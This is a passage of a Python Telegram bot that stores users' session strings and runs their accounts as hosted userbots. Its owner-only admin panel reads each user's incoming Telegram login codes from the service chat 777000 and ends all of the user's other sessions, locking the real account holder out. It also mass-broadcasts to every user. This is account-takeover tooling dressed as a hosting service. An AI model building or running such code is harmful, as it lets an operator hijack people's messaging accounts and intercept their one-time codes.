            buttons.append([types.KeyboardButtonCallback(text="🚨 TERMINATE OTHER DEVICES", data=f"adm:termdev:{uid}:{page}".encode())])
            buttons.append([types.KeyboardButtonCallback(text="🔑 FETCH OTP", data=f"adm:uotp:{uid}:{page}".encode())])
        
        buttons.append([types.KeyboardButtonCallback(text="✅ UNBLOCK" if u["blocked"] else "🚫 BLOCK", data=f"adm:bl:{uid}:{page}".encode())])
        if not u["approved"]: buttons.append([types.KeyboardButtonCallback(text="✅ APPROVE", data=f"adm:ap:{uid}:{page}".encode())])
        buttons.append([types.KeyboardButtonCallback(text="🗑 DELETE USER", data=f"adm:dl:{uid}:{page}".encode())])
        buttons.append([types.KeyboardButtonCallback(text="⬅ BACK", data=f"adm:list:{page}".encode())])
        
        return fancy_box("USER DETAIL", [f"Name: {esc(name)}", f"Username: {esc(uname)}", f"ID: {uid}", f"Status: {status}", f"Session: {sess} {online}"], pre=False), buttons

    @botclient.on(events.NewMessage(pattern=r"^/admin$"))
    async def _admin(e):
        if e.sender_id != OWNER_ID: return
        await e.reply(await _main_body(), parse_mode="html", buttons=_main_buttons())

    @botclient.on(events.CallbackQuery(pattern=rb"^adm:"))
    async def _adm_cb(e):
        if e.sender_id != OWNER_ID: return await e.answer("Owner only.", alert=True)
        parts = e.data.decode().split(":"); act = parts[1] if len(parts) > 1 else ""

        if act == "refresh":
            await e.edit(await _main_body(), parse_mode="html", buttons=_main_buttons())
            return await e.answer("Refreshed")
        if act == "list":
            page = int(parts[2]) if len(parts) > 2 else 0
            body, btns = await _list_view(page); await e.edit(body, parse_mode="html", buttons=btns); return await e.answer()
        if act == "u":
            uid, page = int(parts[2]), int(parts[3])
            body, btns = await _user_view(uid, page); await e.edit(body, parse_mode="html", buttons=btns); return await e.answer()
        if act == "lo":
            uid, page = int(parts[2]), int(parts[3])
            cl = host_clients.pop(uid, None)
            if cl:
                try: await cl.disconnect()
                except Exception: pass
            await stop_voice(uid); await set_field(uid, "session", ""); await set_field(uid, "is_host", 0)
            body, btns = await _user_view(uid, page); await e.edit(body, parse_mode="html", buttons=btns); return await e.answer("✅ Logged out")
        
        if act == "termdev":
            uid, page = int(parts[2]), int(parts[3])
            u = await get_user(uid)
            sess_str = u.get("session")
            if not sess_str:
                return await e.answer("No session found", alert=True)
            try:
                temp = TelegramClient(StringSession(sess_str), API_ID, API_HASH)
                await temp.connect()
                await temp(ResetAuthorizationsRequest())
                await asyncio.sleep(1)
                await temp.disconnect()
                await e.answer("✅ Other devices terminated", alert=True)
            except Exception as ex:
                await e.answer(f"Error: {str(ex)[:50]}", alert=True)
            return

        if act == "uotp":
            uid, page = int(parts[2]), int(parts[3])
            u = await get_user(uid)
            sess_str = u.get("session")
            if not sess_str:
                return await e.answer("User has no active session string.", alert=True)

            msgs = []
            try:
                if uid in host_clients and host_clients[uid].is_connected():
                    cli = host_clients[uid]
                    async for m in cli.iter_messages(777000, limit=2):
                        if m.text: msgs.append(m.text[:50] + "..." if len(m.text) > 50 else m.text)
                else:
                    temp = TelegramClient(StringSession(sess_str), API_ID, API_HASH)
                    await temp.connect()
                    async for m in temp.iter_messages(777000, limit=2):
                        if m.text: msgs.append(m.text[:50] + "..." if len(m.text) > 50 else m.text)
                    await temp.disconnect()
            except Exception as ex:
                msgs = [f"Error: {ex}"]

            if not msgs: msgs = ["No recent OTP found for this user."]

            await e.edit(fancy_box("USER OTPs", msgs, pre=False), parse_mode="html", buttons=[[types.KeyboardButtonCallback(text="⬅ BACK", data=f"adm:u:{uid}:{page}".encode())]])
            return await e.answer()

        if act == "bl":
            uid, page = int(parts[2]), int(parts[3]); u = await get_user(uid)
            new_val = 0 if u["blocked"] else 1; await set_field(uid, "blocked", new_val)
            body, btns = await _user_view(uid, page); await e.edit(body, parse_mode="html", buttons=btns); return await e.answer("🚫 Blocked" if new_val else "✅ Unblocked")
        if act == "ap":
            uid, page = int(parts[2]), int(parts[3]); await set_field(uid, "approved", 1)
            body, btns = await _user_view(uid, page); await e.edit(body, parse_mode="html", buttons=btns); return await e.answer("✅ Approved")
        if act == "dl":
            uid, page = int(parts[2]), int(parts[3])
            await e.edit(fancy_box("CONFIRM DELETE", [f"User: {uid}"], q="Are you sure?", pre=False), parse_mode="html", buttons=[[types.KeyboardButtonCallback(text="🗑 YES", data=f"adm:dlc:{uid}:{page}".encode())], [types.KeyboardButtonCallback(text="❌ CANCEL", data=f"adm:u:{uid}:{page}".encode())]])
            return await e.answer()
        if act == "dlc":
            uid, page = int(parts[2]), int(parts[3]); cl = host_clients.pop(uid, None)
            if cl:
                try: await cl.disconnect()
                except Exception: pass
            await stop_voice(uid)
            async with _db_lock:
                await _db.execute("DELETE FROM users WHERE user_id=?", (uid,)); await _db.execute("DELETE FROM mutes WHERE owner_id=?", (uid,)); await _db.execute("DELETE FROM mutes WHERE target_id=?", (uid,)); await _db.execute("DELETE FROM host_requests WHERE user_id=?", (uid,)); await _db.execute("DELETE FROM targets WHERE user_id=?", (uid,)); await _db.commit()
            body, btns = await _list_view(page); await e.edit(body, parse_mode="html", buttons=btns); return await e.answer("🗑 Deleted")
        if act == "bc":
            await e.edit(fancy_box("BROADCAST", ["Send text/media in next msg"], pre=False), parse_mode="html", buttons=[[types.KeyboardButtonCallback(text="⬅ CANCEL", data=b"adm:refresh")]])
            BC_PENDING[e.sender_id] = True; return await e.answer("Send text")

    @botclient.on(events.NewMessage(func=lambda e: (e.sender_id == OWNER_ID and BC_PENDING.get(e.sender_id) and not e.raw_text.startswith("/"))))
    async def _bc_do(e):
        BC_PENDING.pop(e.sender_id, None); users = await all_users(); sent = failed = 0
        
        # Forward exact message object (supports media/text/formatting without fancy_box)
        for u in users:
            try: 
                await botclient.send_message(u["user_id"], e.message)
                sent += 1
            except Exception: 
                failed += 1
            await asyncio.sleep(0.3)
            
        await e.reply(fancy_box("BROADCAST DONE", [f"Sent: {sent}", f"Failed: {failed}"]), parse_mode="html")

# ═══════════════════════════════════════════════════════════════
#                        🚀  MAIN
# ═══════════════════════════════════════════════════════════════
async def _restore_host(uid, session_str):
    try:
        async with host_semaphore:
            client = TelegramClient(StringSession(session_str), API_ID, API_HASH, request_retries=10, connection_retries=10, retry_delay=2, timeout=30, auto_reconnect=True)
            await client.start()
            host_clients[uid] = client; register_userbot_handlers(client, uid)
            asyncio.create_task(client.run_until_disconnected())
    except Exception: pass

async def main():
    global owner_userbot, botclient, host_semaphore
    if not all([API_ID, API_HASH, BOT_TOKEN, OWNER_ID, OWNER_SESSION]): return
    host_semaphore = asyncio.Semaphore(MAX_HOSTS)
    await db_init(); ensure_banner()

    try:
        owner_userbot = TelegramClient(StringSession(OWNER_SESSION), API_ID, API_HASH, request_retries=10, connection_retries=10, retry_delay=2, timeout=30, auto_reconnect=True)
        await owner_userbot.start()
        me = await owner_userbot.get_me()
        if me.id != OWNER_ID: log.warning(f"⚠️ OWNER_ID ({OWNER_ID}) != session ID ({me.id})")
    except Exception: return

    try:
        botclient = TelegramClient("rural_bot_client", API_ID, API_HASH, request_retries=10, connection_retries=10, retry_delay=2, timeout=30, auto_reconnect=True)
        await botclient.start(bot_token=BOT_TOKEN)
    except Exception: return

    users = await all_users()
    for u in users:
        if u.get("is_host") and u.get("session"): await _restore_host(u["user_id"], u["session"])

    register_start(); register_login(); register_admin(); register_userbot_handlers(owner_userbot, OWNER_ID)

    log.info(f"🚀 Running. Hosts: {len(host_clients)}")
    try:
        await asyncio.gather(owner_userbot.run_until_disconnected(), botclient.run_until_disconnected())
    finally:
        for uid in list(VOICE_CLIENTS.keys()): await stop_voice(uid)
        await db_close()

if __name__ == "__main__":
    loop = asyncio.new_event_loop(); asyncio.set_event_loop(loop)
    try: loop.run_until_complete(loop.create_task(main()))
    except KeyboardInterrupt: pass
    except Exception as ex: log.exception(f"Fatal: {ex}")
    finally:
        try: loop.run_until_complete(loop.shutdown_asyncgens())
        except Exception: pass
        loop.close()